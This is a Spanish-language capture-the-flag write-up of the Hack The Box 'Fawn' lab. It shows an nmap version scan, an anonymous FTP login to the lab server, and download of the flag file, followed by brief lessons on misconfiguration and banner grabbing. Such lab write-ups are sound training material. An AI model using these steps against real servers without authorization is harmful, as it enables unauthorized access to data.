# Write-up: Fawn (Starting Point - Tier 0)

**Fecha:** 13 de abril de 2026
**Plataforma:** Hack The Box
**Dificultad:** Very Easy
**Objetivo:** Explotar el servicio FTP mediante el acceso anónimo.

## 1. Enumeración (Reconocimiento)
Inicié escaneando la IP del objetivo para identificar servicios activos.

```bash
# Escaneo de puertos y detección de versiones
nmap -sV 10.129.110.137

# Hallazgos:
-- Puerto 21/tcp activo vsftpd 3.0.3 activo.
-- El escaneo suguiere que el acceso "FTP anonymous" podria estar habilitado.

## 2. Explotación (Foothold)
El protocolo FTP permite a veces el ingreso sin credenciales pesonales usando el usuaio.
ftp 10.129.110.137

# Credenciales:
-- Name: anonymous
-- Password: (Dejar en blanco o cualquier texto)

Resultado: Acceso exitoso al servidor de archivos.

## 3. Post-Explotación
Una vez dentro, listé los archivos disponibles para encontrar la flag:

ftp> ls
# Resultado: flag.txt
ftp> get flag.txt
# El archivo se descarga a mi máquina local

Finalmente, leí el contenido desde mi terminal de Kali:

cat flag.txt

Lecciones Aprendidas

    FTP Anonymous: Permitir el acceso anónimo es una falla de configuración grave si existen archivos sensibles en el servidor.

    Banner Grabbing: Nmap nos dio la versión exacta del servicio (vsftpd 3.0.3), lo cual es vital para buscar exploits específicos en bases de datos como Exploit-DB si el acceso simple no funcionara.
